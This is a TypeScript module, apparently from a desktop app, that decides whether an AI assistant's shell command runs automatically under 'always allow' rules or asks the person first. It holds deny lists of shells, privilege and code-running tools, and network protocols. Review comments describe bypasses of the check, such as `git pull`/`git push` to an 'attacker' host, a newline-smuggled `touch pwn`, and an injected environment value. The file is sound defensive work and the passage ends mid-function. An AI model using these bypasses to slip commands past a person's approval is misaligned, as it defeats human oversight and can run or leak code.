// "Always allow" for the AI's terminal runs (docs/decisions/20261201-terminal-always-allow.md), modelled on Claude Code's
// Bash permission rules (code.claude.com/docs/en/permissions): a rule is a command pattern (`npm run *`, `ffmpeg *`, an
// exact line) for one folder on this computer, kept per person by the desktop app alone. Unit-tested in
// tests/unit/e-terminal-rules.test.ts.
//
// A line runs without the person's click only when EVERY part of it (split on && || ; | |& &) is covered: by a rule of
// the run's folder, or by Claude Code's read-only set. Anything this module cannot read for certain is asked, never
// guessed: an unquoted `#` (interactive zsh does not treat it as a comment), `!` and `^` (history expansion, zsh's
// EXTENDED_GLOB), any unquoted ( ) { } (subshells, groups, functions, brace expansion), `$` and backticks (expansions
// and command substitution), control characters (a newline, a carriage return, a tab), Unicode spaces and invisible
// characters. Windows PowerShell has a reader of its own (terminal-rules-ps.ts): one plain command with constant words;
// fish and other shells are asked every time for now.
// A rule is never offered for what it could not show in full: runners of code get exact lines only, installs and
// shells with -c are asked every time, and a part whose paths or flags leave the folder is asked.
import { spawnSync } from 'node:child_process'
import { closeSync, existsSync, lstatSync, mkdtempSync, openSync, readdirSync, readFileSync, readSync, realpathSync, rmdirSync, statSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, isAbsolute, join, relative, resolve, sep, win32 } from 'node:path'
import { bindReadOnly, PS_OFFER_CMDLETS, PS_PATH_CMDLETS, PS_PIPE_SHAPERS, psCommand, psLine, psOfferParamRefused, psReadOnly, psTakesPath, realWinFs, winDriveFolder, winPathsInside, winWithin, type PsWord, type WinFs } from './terminal-rules-ps'
export { ruleStart } from './terminal'

/** a rule: a Claude Code style pattern for the runs that start in `folder` (a real path) or a folder under it */
export interface TermRule {
  id: string
  pattern: string
  folder: string
  /** ISO time it was added */
  at: string
}

/** the shell of the AI's tab: the POSIX family, and Windows PowerShell on Windows (terminal-rules-ps.ts); fish and
 * others are asked every time */
export type TermShell = 'posix' | 'fish' | 'powershell' | 'other'

export function shellKind(argv0: string): TermShell {
  const base = (argv0.split(/[\\/]/).pop() || '').toLowerCase().replace(/\.exe$/, '')
  if (['sh', 'bash', 'zsh', 'dash', 'ksh', 'mksh'].includes(base)) return 'posix'
  if (base === 'fish') return 'fish'
  if (base === 'powershell' || base === 'pwsh') return 'powershell'
  return 'other'
}

export interface MatchInput {
  command: string
  /** the real path of the folder the run starts in */
  folder: string
  home: string
  platform: NodeJS.Platform
  shell: TermShell
  rules: readonly TermRule[]
  /** Windows: the file system checks of the PowerShell reader (tests give their own) */
  winFs?: WinFs
  /** secret places beside SECRET_PLACES, as real paths (the app's own data folder): reads there ask */
  secret?: readonly string[]
  /** a git read in a repository: would its config start a program (gitRunsPrograms; tests give their own) */
  gitRunsPrograms?: (folder: string) => boolean
}

/** why a line is asked without an Always button */
export type NoAlways = 'platform' | 'form' | 'never' | 'outside' | 'too many' | 'unshowable' | 'person'

export type Decision =
  /** every part covered: `rules` are the patterns that covered parts (none: the read-only set alone) */
  | { kind: 'allow'; rules: TermRule[] }
  /** ask the person; `offer`: the rules "Always allow" would add (empty: no Always button, `why` says why) */
  | { kind: 'ask'; offer: string[]; why?: NoAlways }

/** at most this many rules from one answer (Claude Code saves up to 5 for one compound command) */
export const OFFER_MAX = 5
/** at most this many rules per person on one computer */
export const RULES_MAX = 500

// ------------------------------------------------------------------ tokenizer

export interface Word {
  /** as typed (quotes kept): what patterns match */
  raw: string
  /** after quote removal */
  value: string
  /** some of it was quoted */
  quoted: boolean
  /** an unquoted glob character (* ? [) */
  glob: boolean
}
type Tok = { t: 'w'; w: Word } | { t: 'op'; op: string } | { t: 'redir'; op: string; fd: string }

/** Unicode spaces other than the plain space, invisible format characters and the BOM: refused anywhere in a line */
export const ODD_CHAR = /[\u00a0\u1680\u2000-\u200f\u2028-\u202f\u205f-\u2064\u2066-\u206f\u3000\ufeff\u00ad\u034f\u061c\u115f\u1160\u17b4\u17b5\u180b-\u180e\u3164\uffa0\ufe00-\ufe0f]/

const OPS = ['&&', '||', '|&', ';;', ';', '|', '&']

/** A variable reference `$NAME` or `${NAME}` as the lexer keeps it inside a word: a control character no line holds
 * (they are refused), the name, another one. Only a `for` loop's own name is put back (unrollLoops); any other is
 * refused. */
const VAR_OPEN = '\u0001'
const VAR_CLOSE = '\u0002'
const VAR_REF = /^\$(?:([A-Za-z_][A-Za-z0-9_]*)|\{([A-Za-z_][A-Za-z0-9_]*)\})/

/** Split a POSIX shell line into words, separators and redirects, or null where it cannot be read for certain. A
 * `for NAME in WORDS; do …; done` loop comes back unrolled (unrollLoops): its body once per value, `$NAME` put in. */
export function tokenize(line: string): Tok[] | null {
  return tokenizeAs(line, {})
}

/** decide()'s own reading (asks audit #9, 2026-12-10): also `( … )` subshells at a command's start (ops `(` and `)`),
 * and variables (`$HOME`) left in words as markers: a part with one is covered only by an exact rule of its line. */
function tokenizeAs(line: string, o: { vars?: boolean; parens?: boolean }): Tok[] | null {
  const toks = lex(line, !!o.parens)
  if (!toks) return null
  const out = unrollLoops(toks)
  // a `$` the loops did not account for (`$HOME`, a name after its loop): not read here
  if (!out || (!o.vars && out.some((t) => t.t === 'w' && t.w.raw.includes(VAR_OPEN)))) return null
  return out
}

/** a variable's marker back as the shell spells it: `$NAME`, or `${NAME}` before a letter, digit or `_` */
const showVars = (raw: string) => raw.replace(/\u0001([A-Za-z_][A-Za-z0-9_]*)\u0002(?=([A-Za-z0-9_])?)/g, (_m, name: string, next?: string) => (next ? `\${${name}}` : `$${name}`))

function lex(line: string, parens = false): Tok[] | null {
  if (ODD_CHAR.test(line)) return null
  // a control character (a newline, a carriage return, a tab, ...): the shell reads it as a separator or a key, not as a
  // plain character (review of #918: `make build\ntouch pwn` ran two commands under `make *`)
  if (/[\u0000-\u001f\u007f-\u009f]/.test(line)) return null
  // zsh and bash history: `^old^new` at the start of a line
  if (/^\s*\^/.test(line)) return null
  const out: Tok[] = []
  let i = 0
  const n = line.length
  let depth = 0
  while (i < n) {
    const c = line[i]!
    if (c === ' ') { i++; continue }
    if (parens) {
      const last = out.at(-1)
      // `(` where a command starts: a subshell; never `((` (arithmetic), `()` (zsh runs `() cmd` as a function) or
      // `(` anywhere else (a glob qualifier or a function's name)
      if (c === '(' && (!last || last.t === 'op')) {
        if (line[i + 1] === '(' || /^\(\s*\)/.test(line.slice(i))) return null
        out.push({ t: 'op', op: '(' })
        depth++
        i++
        continue
      }
      if (c === ')' && depth > 0) {
        if (!last || last.t === 'redir' || (last.t === 'op' && last.op !== ';')) return null
        out.push({ t: 'op', op: ')' })
        depth--
        i++
        continue
      }
    }
    if (c === '&' && line[i + 1] === '>') {
      const two = line.startsWith('&>>', i) ? '&>>' : '&>'
      out.push({ t: 'redir', op: two, fd: '' })
      i += two.length
      continue
    }
    // separators
    const op = OPS.find((o) => line.startsWith(o, i))
    if (op) {
      if (op === ';;') return null
      out.push({ t: 'op', op })
      i += op.length
      continue
    }
    // redirects, with an optional file descriptor number written right before them
    if (c === '<' || c === '>') {
      const m = /^(<>|>>|>\||>&|<&|>|<)/.exec(line.slice(i))!
      if (line[i + m[0].length] === '(') return null
      out.push({ t: 'redir', op: m[0], fd: '' })
      i += m[0].length
      continue
    }
    // a word
    let raw = ''
    let value = ''
    let quoted = false
    let glob = false
    let ended = false
    while (i < n && !ended) {
      const ch = line[i]!
      if (ch === "'") {
        const close = line.indexOf("'", i + 1)
        if (close < 0) return null
        raw += line.slice(i, close + 1)
        value += line.slice(i + 1, close)
        quoted = true
        i = close + 1
        continue
      }
      if (ch === '"') {
        let j = i + 1
        let v = ''
        for (; j < n; j++) {
          const d = line[j]!
          if (d === '"') break
          // a plain variable (`"$d"`, `"${d}"`): kept as a marker for a loop's name; other expansions, command
          // substitution and history expansion happen inside double quotes too
          if (d === '$') {
            const m = VAR_REF.exec(line.slice(j))
            // zsh edits a value with a modifier or a subscript right after the name (`$d:s/x/y/`, `$d:h`, `$d[2]`), in
            // double quotes too: what runs would not be the value (security review of this change)
            if (!m || /[:[]/.test(line[j + m[0].length] ?? '')) return null
            v += VAR_OPEN + (m[1] ?? m[2]) + VAR_CLOSE
            j += m[0].length - 1
            continue
          }
          // `!` inside double quotes: only where no shell reads a history designator after it (`"!.env*"`, `"!/x"`); the
          // AI's tabs turn history expansion off anyway (common/terminal-ai-shell.ts, historyOffLine)
          if (d === '!' && !/^[./" =]/.test(line[j + 1] ?? '')) return null
          if (d === '`') return null
          if (d === '\\') {
            const e = line[j + 1]
            if (e === undefined) return null
            if ('"\\$`'.includes(e)) { v += e; j++; continue }
            v += d
            continue
          }
          v += d
        }
        if (j >= n) return null
        // (a variable in it: the raw text carries the marker too, so a loop's value goes into what patterns match)
        raw += v.includes(VAR_OPEN) ? `"${v.replace(/["\\$`]/g, (x) => `\\${x}`)}"` : line.slice(i, j + 1)
        value += v
        quoted = true
        i = j + 1
        continue
      }
      if (ch === '\\') {
        const e = line[i + 1]
        if (e === undefined) return null
        raw += ch + e
        value += e
        quoted = true
        i += 2
        continue
      }
      // a plain variable (`$d`, `${d}`): a marker, put back only for a loop's own name
      if (ch === '$') {
        const m = VAR_REF.exec(line.slice(i))
        if (!m || /[:[]/.test(line[i + m[0].length] ?? '')) return null
        raw += VAR_OPEN + (m[1] ?? m[2]) + VAR_CLOSE
        value += VAR_OPEN + (m[1] ?? m[2]) + VAR_CLOSE
        i += m[0].length
        continue
      }
      // anything with a meaning of its own outside quotes: asked
      // `^` in a word: zsh's EXTENDED_GLOB reads it as "not" (`cat ^a.txt` reads every other file): asked too
      // (a subshell's `)` ends the word before it)
      if (parens && depth > 0 && ch === ')') { ended = true; break }
      if ('#!(){}`^'.includes(ch)) return null
      if (ch === ' ' || ch === ';' || ch === '|' || ch === '&' || ch === '<' || ch === '>') {
        ended = true
        break
      }
      if ('*?['.includes(ch)) glob = true
      // zsh: `=cmd` at the start of a word is the path of cmd
      if (ch === '=' && raw === '') return null
      // a `~` the shell expands: `~user` at the start of a word, and after `=` or `:` (assignments, zsh's
      // `--opt=~/x`): not read here. In the middle of a word (`HEAD~1`) it is a plain character.
      if (ch === '~' && (raw === '' ? line[i + 1] !== undefined && !'/ '.includes(line[i + 1]!) && !';|&<>'.includes(line[i + 1]!) && !(parens && depth > 0 && line[i + 1] === ')') : /[=:]$/.test(raw))) return null
      raw += ch
      value += ch
      i++
    }
    // a file descriptor number right before a redirect (`2>`, `2>&1`): part of the redirect
    if (!quoted && /^\d+$/.test(raw) && (line[i] === '<' || line[i] === '>')) {
      const m = /^(<>|>>|>\||>&|<&|>|<)/.exec(line.slice(i))!
      if (line[i + m[0].length] === '(') return null
      out.push({ t: 'redir', op: m[0], fd: raw })
      i += m[0].length
      continue
    }
    out.push({ t: 'w', w: { raw, value, quoted, glob } })
  }
  return depth === 0 ? out : null
}

// ------------------------------------------------------------------ loops

/** zsh and bash names a loop must not take: a value there changes how the shell finds programs or what it runs
 * (zsh's `path` is PATH, `cdpath`, `fpath`, `module_path`, the prompt and its tables); upper-case names are refused by
 * the name rule itself (PATH, IFS, HOME, CDPATH, ...) */
const LOOP_NAME_REFUSED = new Set(['path', 'cdpath', 'fpath', 'manpath', 'mailpath', 'module', 'psvar', 'prompt', 'argv', 'status', 'pipestatus', 'histchars', 'histcmd', 'watch', 'fignore', 'signals', 'options', 'parameters', 'functions', 'aliases', 'galiases', 'saliases', 'builtins', 'commands', 'history', 'historywords', 'jobdirs', 'jobstates', 'jobtexts', 'modules', 'nameddirs', 'reswords', 'userdirs', 'usergroups', 'dirstack', 'funcstack', 'widgets', 'keymaps', 'zle', 'term', 'termcap', 'terminfo', 'errnos', 'sysparams', 'mapfile', 'langinfo', 'random', 'seconds', 'lineno', 'match', 'mbegin', 'mend', 'reply', 'precmd', 'preexec', 'chpwd', 'periodic'])
const LOOP_NAME = /^[a-z][a-z0-9]{0,15}$/
/** a loop's value that reads the same quoted or not, in zsh and bash: no space, glob, quote, `~`, `$` or `=` */
const LOOP_VALUE = /^[A-Za-z0-9._@%+,:\/-]+$/
const KEYWORD = /^(if|then|else|elif|fi|for|while|until|do|done|case|esac|select|function|coproc|\[\[|\]\]|repeat|foreach|end|in|time|!)$/

/** `for NAME in WORDS; do BODY; done`, anywhere a command may start, as the shell runs it: BODY once per value with the
 * value put in for `$NAME` / `${NAME}` (quoted or not: the value has no space or glob, so both read alike), the copies
 * joined with `;`. Only plain loops: a name that is not a shell special, one or more plain values, a body of plain
 * commands ending in `;` (no other keyword in it: no nested loop or `if`), and after `done` nothing or a separator
 * (no redirect or pipe of the whole loop is folded). Anything else: null (asked). A line with no loop is unchanged. */
function unrollLoops(toks: Tok[]): Tok[] | null {
  const out: Tok[] = []
  const word = (t: Tok | undefined, v?: string) => t?.t === 'w' && !t.w.quoted && (v === undefined || t.w.value === v)
  let start = true
  for (let i = 0; i < toks.length; i++) {
    const t = toks[i]!
    if (!(start && word(t, 'for'))) {
      out.push(t)
      start = t.t === 'op'
      continue
    }
    const nameTok = toks[i + 1]
    if (!word(nameTok) || !word(toks[i + 2], 'in')) return null
    const name = (nameTok as { w: Word }).w.value
    if (!LOOP_NAME.test(name) || LOOP_NAME_REFUSED.has(name)) return null
    let k = i + 3
    const values: string[] = []
    for (; k < toks.length; k++) {
      const v = toks[k]!
      if (v.t === 'op') break
      if (v.t !== 'w' || v.w.glob || v.w.raw.includes(VAR_OPEN) || !LOOP_VALUE.test(v.w.value)) return null
      values.push(v.w.value)
    }
    if (!values.length || toks[k]?.t !== 'op' || (toks[k] as { op: string }).op !== ';' || !word(toks[k + 1], 'do')) return null
    // the body: up to the `done` that starts a command after a `;`
    const body: Tok[] = []
    let j = k + 2
    let bodyStart = true
    for (; j < toks.length; j++) {
      const b = toks[j]!
      if (bodyStart && word(b, 'done')) break
      if (bodyStart && b.t === 'w' && !b.w.quoted && KEYWORD.test(b.w.value)) return null
      body.push(b)
      bodyStart = b.t === 'op'
    }
    if (j >= toks.length || body.length < 2) return null
    const last = body.at(-1)!
    if (last.t !== 'op' || last.op !== ';') return null
    body.pop()
    const after = toks[j + 1]
    if (after && (after.t !== 'op' || after.op === '|' || after.op === '|&')) return null
    const marker = VAR_OPEN + name + VAR_CLOSE
    values.forEach((value, n) => {
      if (n > 0) out.push({ t: 'op', op: ';' })
      for (const b of body) {
        if (b.t !== 'w' || !b.w.raw.includes(marker)) { out.push(b); continue }
        out.push({ t: 'w', w: { ...b.w, raw: b.w.raw.split(marker).join(value), value: b.w.value.split(marker).join(value), quoted: true } })
      }
    })
    i = j
    start = false
  }
  return out
}

// ------------------------------------------------------------------ parts

/** `dup`: the descriptor a copy redirect points at (`2>&1`: '1') */
interface Redirect { op: string; fd: string; target: Word | null; dup?: string }
interface Part {
  words: Word[]
  redirects: Redirect[]
  /** after a pipe: its input is the part before */
  piped?: boolean
  /** subshells `(` that start right before this part, and `)` that end right after it (decide() keeps the folder a
   * `cd` inside one changed only until its `)`) */
  open?: number
  close?: number
}

/** The line's parts, or null when a separator has nothing on one side (a trailing && || |, or two in a row). */
function partsOf(toks: Tok[]): Part[] | null {
  const parts: Part[] = []
  let cur: Part = { words: [], redirects: [] }
  /** a `)` just ended the part before: a separator may follow with nothing new on its left */
  let closed = false
  for (let i = 0; i < toks.length; i++) {
    const t = toks[i]!
    if (t.t === 'op' && t.op === '(') {
      if (cur.words.length || cur.redirects.length || closed) return null
      cur.open = (cur.open ?? 0) + 1
      continue
    }
    if (t.t === 'op' && t.op === ')') {
      if (cur.words.length || cur.redirects.length) {
        parts.push(cur)
        cur = { words: [], redirects: [] }
      } else if (!closed || !parts.length || cur.open) return null
      const last = parts.at(-1)!
      last.close = (last.close ?? 0) + 1
      closed = true
      continue
    }
    if (closed && t.t !== 'op') return null
    if (t.t === 'op' && closed) {
      closed = false
      cur = { words: [], redirects: [], ...(t.op === '|' || t.op === '|&' ? { piped: true } : {}) }
      if (i === toks.length - 1 && t.op !== ';' && t.op !== '&') return null
      continue
    }
    if (t.t === 'op') {
      if (!cur.words.length && !cur.redirects.length) return null
      parts.push(cur)
      cur = { words: [], redirects: [], ...(t.op === '|' || t.op === '|&' ? { piped: true } : {}) }
      // a line may end with ; or & (a job in the background), never with && || | |&
      if (i === toks.length - 1 && t.op !== ';' && t.op !== '&') return null
      continue
    }
    if (t.t === 'redir') {
      const next = toks[i + 1]
      // only stdin, stdout and stderr (docs/decisions/20261206-terminal-discard-redirects.md): a descriptor above 2
      // (`3>x`, `2>&3`) may be one the shell inherited, open on a file the line does not show
      if (t.fd !== '' && !/^[012]$/.test(t.fd)) return null
      if (t.op === '>&' || t.op === '<&') {
        // `>&1`, `2>&1`: a copy of stdin, stdout or stderr (into the pipe or the terminal), not a file
        if (next?.t === 'w' && /^[012]$/.test(next.w.value) && !next.w.quoted) {
          cur.redirects.push({ op: t.op, fd: t.fd, target: null, dup: next.w.value })
          i++
          continue
        }
        // `>&-` closes a descriptor (the next file the program opens takes its number, and its output goes there),
        // `>&3`, `>&word` (a file in bash and zsh): not read here
        return null
      }
      if (next?.t !== 'w') return null
      cur.redirects.push({ op: t.op, fd: t.fd, target: next.w })
      i++
      continue
    }
    cur.words.push(t.w)
  }
  if (cur.words.length || cur.redirects.length) parts.push(cur)
  // a subshell after a pipe: every command in it may read the pipe (`x | (true; sqlite3 db)`)
  const stack: boolean[] = []
  for (const p of parts) {
    const fed = !!p.piped || stack.some(Boolean)
    for (let k = 0; k < (p.open ?? 0); k++) stack.push(fed)
    if (stack.some(Boolean)) p.piped = true
    for (let k = 0; k < (p.close ?? 0); k++) stack.pop()
  }
  return parts.length ? parts : null
}

const NAME_RE = /^[A-Za-z_][A-Za-z0-9_]*$/
/** leading assignments that are stripped before matching (Claude Code strips "known-safe" ones); any other stops a match */
/** No variable is "safe" (final pass of #918: make, npm, go and the rest read the environment, so
 * `NODE_ENV='x;touch pwn' make build` runs code): any leading assignment stops every rule match. */
const safeEnvName = (_n: string) => false

function assignmentOf(w: Word): string | null {
  const eq = w.raw.indexOf('=')
  if (eq <= 0) return null
  const name = w.raw.slice(0, eq)
  return NAME_RE.test(name) ? name : null
}

/** Claude Code's wrappers that run their argument as the command: stripped before matching. Not for the read-only set:
 * wrappers that write a file or detach (`nohup` writes nohup.out and ignores hangups; re-audit 12-03b P3-C) */
const WRAPPERS = new Set(['timeout', 'time', 'nice', 'nohup', 'stdbuf', 'command', 'builtin', 'noglob'])
const WRITING_WRAPPERS = new Set(['nohup'])
/** a stripped wrapper writes a file: nohup (nohup.out), GNU time with an output file (`-o`, `-a`, and any long option,
 * since GNU takes abbreviations such as `--o=f`; review of #1035). Such a part is never read-only, and only an exact
 * rule of the whole part (wrapper included) covers it. */
function wrapperWrites(n: Normal): boolean {
  if (n.wrappers?.some((x) => WRITING_WRAPPERS.has(x))) return true
  return !!n.wrappers?.includes('time') && n.wrapperArgs.some((x) => /^(-[a-zA-Z]*[oa]|--)/.test(x.value))
}
/** options of a wrapper that take the next word as their value */
const WRAPPER_VALUE_OPTS: Record<string, Set<string>> = {
  timeout: new Set(['-s', '--signal', '-k', '--kill-after']),
  nice: new Set(['-n', '--adjustment']),
  stdbuf: new Set(['-i', '-o', '-e', '--input', '--output', '--error']),
  time: new Set(['-f', '--format', '-o', '--output']),
}

export interface Normal {
  words: Word[]
  /** a leading assignment of a variable that is not on the safe list */
  unsafeEnv: string | null
  /** the stripped wrappers' own options and values (`time -o ~/.zshrc`): their paths are checked like the command's */
  wrapperArgs: Word[]
  /** the wrappers stripped (`nohup`: never in the read-only set) */
  wrappers?: string[]
}

function normalize(p: Part): Normal {
  let words = [...p.words]
  let unsafeEnv: string | null = null
  const wrapperArgs: Word[] = []
  const wrappers: string[] = []
  for (let guard = 0; guard < 20 && words.length; guard++) {
    const w = words[0]!
    const name = assignmentOf(w)
    if (name) {
      if (!safeEnvName(name)) { unsafeEnv = name; break }
      words = words.slice(1)
      continue
    }
    const cmd = w.quoted ? null : w.value
    if (cmd && WRAPPERS.has(cmd)) {
      // `command -v x` and `command -V x` look a command up: not a wrapper
      if (cmd === 'command' && words[1] && /^-[vV]/.test(words[1].value)) break
      let i = 1
      const takes = WRAPPER_VALUE_OPTS[cmd]
      while (i < words.length && words[i]!.value.startsWith('-') && words[i]!.value !== '--') {
        if (takes?.has(words[i]!.value)) i++
        i++
      }
      if (words[i]?.value === '--') i++
      // timeout's duration
      if (cmd === 'timeout' && i < words.length) i++
      wrapperArgs.push(...words.slice(1, i))
      wrappers.push(cmd)
      words = words.slice(i)
      continue
    }
    // (xargs is never stripped: what it runs comes from its input, which the line does not show; security review of
    // #918: `echo '\x2f…' | xargs cat`. It is on the never-covered list.)
    break
  }
  return { words, unsafeEnv, wrapperArgs, wrappers }
}

// ------------------------------------------------------------------ what is never covered

const SHELLS = new Set(['sh', 'bash', 'zsh', 'dash', 'ksh', 'mksh', 'fish', 'csh', 'tcsh', 'pwsh', 'powershell'])
/** runners of code: an exact rule only; with no script at all (reading stdin) or after a pipe asked every time.
 * Lower case: compared case-folded (Windows and the Mac's disk find `Rscript` as `rscript`) */
const RUNNERS = new Set(['node', 'nodejs', 'python', 'python3', 'python2', 'py', 'pythonw', 'ruby', 'perl', 'php', 'deno', 'bun', 'lua', 'luajit', 'rscript', 'r', 'osascript', 'tclsh', 'wish', 'expect', 'jshell', 'irb', 'julia', ...SHELLS])
/** a runner by its name: the list, or a versioned python/perl/ruby/lua/php (`python3.12`, `perl5.30`) */
const isRunner = (c: string) => { const l = c.toLowerCase(); return RUNNERS.has(l) || /^(python|pythonw|perl|ruby|lua|php|node)\d+(\.\d+)*$/.test(l) }
/** programs that read commands from their input and have a command of their own that runs a shell (sqlite3 `.shell`,
 * psql `\!`, mysql `system`, sqlcmd `!!`, gdb `shell`, ed `!`, gnuplot `system`, m4 `syscmd`, ...) or that run the code
 * they read: never after a pipe (security review of #1141). Not here: awk and sed (their program is on the line), pagers
 * and editors (their commands come from the keyboard, not the pipe). */
const PIPED_SHELL_ESCAPES = new Set(['sqlite3', 'sqlite', 'psql', 'mysql', 'mariadb', 'sqlcmd', 'osql', 'isql', 'duckdb', 'mongo', 'mongosh', 'cqlsh', 'clickhouse-client', 'gdb', 'lldb', 'ed', 'ex', 'ftp', 'sftp', 'lftp', 'dc', 'm4', 'ghci', 'scala', 'sbcl', 'guile', 'erl', 'iex', 'racket', 'swipl', 'gnuplot', 'octave', 'maxima', 'sage', 'xonsh', 'nu', 'elvish', 'cmd', 'wsl'])
const NEVER_CMDS = new Set([
  'eval', 'exec', 'source', '.', 'sudo', 'doas', 'su', 'pkexec', 'runas', 'watch', 'setsid', 'flock', 'ionice', 'chroot', 'nsenter', 'unshare',
  'alias', 'unalias', 'export', 'set', 'unset', 'declare', 'typeset', 'readonly', 'local', 'shopt', 'setopt', 'unsetopt', 'emulate', 'enable', 'disable', 'autoload', 'zmodload', 'hash', 'fc', 'history', 'r',
  'env', 'xargs', 'parallel', 'apt', 'apt-get', 'dpkg', 'snap', 'port',
])
/** a protocol or coder name of ffmpeg, ffprobe or magick anywhere in a word (after the start or a filter's separator) */
const MEDIA_PROTOCOL = /(^|[=:,;'"\[\]\s|@])(file|pipe|fd|concat|concatf|subfile|async|cache|crypto|data|tcp|udp|udplite|unix|tls|sctp|rtp|srtp|rtsp|rtmp[a-z]*|ffrtmp[a-z]*|srt|rist|zmq|amqp|ftp|sftp|smb|gopher|gophers|http|https|httpproxy|hls|tee|md5|mmsh|mmst|icecast|ipfs|ipns|prompeg|bluray|dvd|android_content|msl|ephemeral|inline|label|caption|text|url|mvg|svg|pango|ps|eps|pdf)\s*:/i
/** ffmpeg filters that load a program from a file or open a socket */
const CODE_FILTER = /(^|[,;\[\]'"=\s])(ladspa|lv2|frei0r|frei0r_src|zmq|azmq)(=|,|;|\[|$)/i
const FIND_ACTIONS = /^-(exec|execdir|ok|okdir|delete|fprint|fprint0|fprintf|fls|files0-from)$/
/** installs: asked every time on purpose (a first run on a new computer asks once or twice) */
const INSTALL: Record<string, Set<string>> = {
  brew: new Set(['install', 'reinstall', 'upgrade', 'tap', 'bundle']),
  npm: new Set(['i', 'install', 'ci', 'add', 'isntall', 'in', 'ins', 'inst', 'insta', 'instal', 'update', 'up', 'upgrade', 'link', 'ln', 'exec', 'x']),
  pnpm: new Set(['i', 'install', 'add', 'update', 'up', 'upgrade', 'link', 'dlx']),
  yarn: new Set(['add', 'install', 'upgrade', 'up', 'link', 'dlx']),
  bun: new Set(['i', 'install', 'add', 'update', 'link', 'x']),
  pip: new Set(['install', 'download']),
  pip3: new Set(['install', 'download']),
  pipx: new Set(['install', 'run', 'inject']),
  cargo: new Set(['install']),
  go: new Set(['install', 'get']),
  gem: new Set(['install', 'update']),
  uv: new Set(['pip', 'add', 'sync', 'tool']),
  corepack: new Set(['enable', 'install', 'prepare']),
}
/** flags that move the work out of the folder (a prefix, another folder, a global install) */
export const CONTEXT_C = new Set(['grep', 'egrep', 'fgrep', 'rg', 'ag', 'diff', 'git-grep'])
export const LEAVES = /^(--prefix|--cwd|--dir|--manifest-path|--git-dir|--work-tree|--global|--location|--root|--target-dir|--cache|--userconfig|--globalconfig)(=|$)|^-C|^-g$/

/** git subcommands that talk to another repository */
const GIT_NET = new Set(['pull', 'push', 'fetch', 'clone', 'ls-remote', 'remote', 'archive', 'request-pull'])

/** git that reaches a repository the folder does not name for certain (review of #918: `git pull https://attacker/x.git
 * main`, then `git checkout FETCH_HEAD`, then `npm run build` ran the attacker's code with no click; `git push
 * https://attacker/x.git HEAD` sent the code away). Asked every time, no Always, also as an exact line:
 * - an address (`://`, `user@host:`, `host.name:path`, a remote helper `x::…`, a `.git` path) in a subcommand that
 *   talks to another repository, and anything but a plain remote name (`origin`) where it names the repository;
 * - the refs that hold what was fetched or merged last (FETCH_HEAD, ORIG_HEAD, ...), in any git command;
 * - `git submodule` (it reads addresses from .gitmodules, which the line does not show). */
function gitOtherRepo(rest: string[], cwd: string): boolean {
  if (rest.some((v) => /(^|[^A-Za-z_])(FETCH_HEAD|ORIG_HEAD|MERGE_HEAD|CHERRY_PICK_HEAD|REVERT_HEAD|REBASE_HEAD|AUTO_MERGE|BISECT_HEAD)/.test(v))) return true
  const at = rest.findIndex((v) => !v.startsWith('-'))
  const sub = at >= 0 ? rest[at]! : ''
  if (sub === 'submodule') return true
  if (!GIT_NET.has(sub)) return false
  const args = rest.slice(at + 1)
  const address = (v: string) => {
    const x = v.startsWith('-') && v.includes('=') ? v.slice(v.indexOf('=') + 1) : v
    return x.includes('://') || x.includes('::') || /^[^\s/:]*@[^\s/:]+:/.test(x) || /^[^\s/:]+\.[^\s/:]+:/.test(x) || /\.git(\/|$)/i.test(x) || /^file:/i.test(x)
  }
  if (args.some(address)) return true
  // `git remote add x host:path`: in remote's words a `name:` before any `/` is an address
  if (sub === 'remote' && args.some((v) => /^[^/]*:/.test(v))) return true
  // the repository: the first word after the subcommand that is not an option, only a plain remote name that is not a
  // file or folder here (git reads a path there as another repository)
  const repo = sub === 'remote' ? undefined : args.find((v) => !v.startsWith('-'))
  if (repo !== undefined) {
    if (!/^[A-Za-z0-9_][A-Za-z0-9_.-]*$/.test(repo)) return true
    try { lstatSync(join(cwd, repo)); return true } catch { /* not a path here: a remote name */ }
  }
  return false
}

export function never(n: Normal, piped = false, cwd = ''): boolean {
  const w = n.words
  if (!w.length) return false
  const c = w[0]!.value
  if (n.unsafeEnv && /^(PATH|IFS|LD_.*|DYLD_.*|BASH_ENV|ENV|ZDOTDIR|PS\d|PROMPT_COMMAND|SHELLOPTS|BASHOPTS|CDPATH|FPATH|GIT_.*|NODE_OPTIONS|PYTHONSTARTUP|PERL5OPT|RUBYOPT)$/.test(n.unsafeEnv)) return true
  if (NEVER_CMDS.has(c)) return true
  if (c === 'command' && w[1] && /^-[vV]/.test(w[1].value)) return false
  // a shell or runner with an inline program (-c, -e, -lc, --command, -Command, -EncodedCommand)
  if (SHELLS.has(c) && w.slice(1).some((x) => /^-[a-zA-Z]*c[a-zA-Z]*$/.test(x.value) || /^-(-)?command$/i.test(x.value) || /^-e(ncodedcommand)?$/i.test(x.value))) return true
  // a runner whose program may come from its input: no script at all, `-`, or any runner after a pipe (a flag that takes
  // its value as the next word, `python -m code`, `node -r ./x`, `ruby -I lib`, makes that value look like a script:
  // security review of #1141)
  if (isRunner(c) && (w.length === 1 || piped || w.slice(1).some((x) => x.value === '-'))) return true
  // a program with a shell escape of its own, reading its commands from the pipe
  if (piped && PIPED_SHELL_ESCAPES.has(c.toLowerCase())) return true
  if (c === 'find' && w.slice(1).some((x) => FIND_ACTIONS.test(x.value))) return true
  // an unquoted glob that starts with a dash (`-de*`, `-[d]elete`) may expand to an action through a file of that name
  // (security review of #1161)
  if (c === 'find' && w.slice(1).some((x) => x.glob && x.value.startsWith('-'))) return true
  // options that run a program the line does not show, or read the program from the input (security review of #918)
  const rest = w.slice(1).map((x) => x.value)
  if (c === 'git' && rest.some((v) => /^(-c|-x|--exec|--exec-path|--upload-pack|--receive-pack|--config-env|--template)(=|$)/.test(v) || /^-c./.test(v))) return true
  if (c === 'git' && gitOtherRepo(rest, cwd)) return true
  // make: a NAME=value argument overrides a variable the Makefile runs (CC=, SHELL=, .SHELLFLAGS=, MAKEFLAGS=)
  if ((c === 'make' || c === 'gmake') && rest.some((v, i) => /^(--eval|-E$)/.test(v) || v === '-' || /^(--file|--makefile)=-$/.test(v) || (/^-f$/.test(v) && rest[i + 1] === '-') || /^[^-][^=]*=/.test(v))) return true
  if (c === 'swift' && rest.some((v) => v === '-')) return true
  if (piped && rest.includes('-')) return true
  // package managers: a config option of the tool itself (before `--`) that names a program, a shell, a hook or a
  // config file (npm's config flags run as the tool's own settings); after `--` the words go to the script
  if (['npm', 'pnpm', 'yarn', 'bun'].includes(c)) {
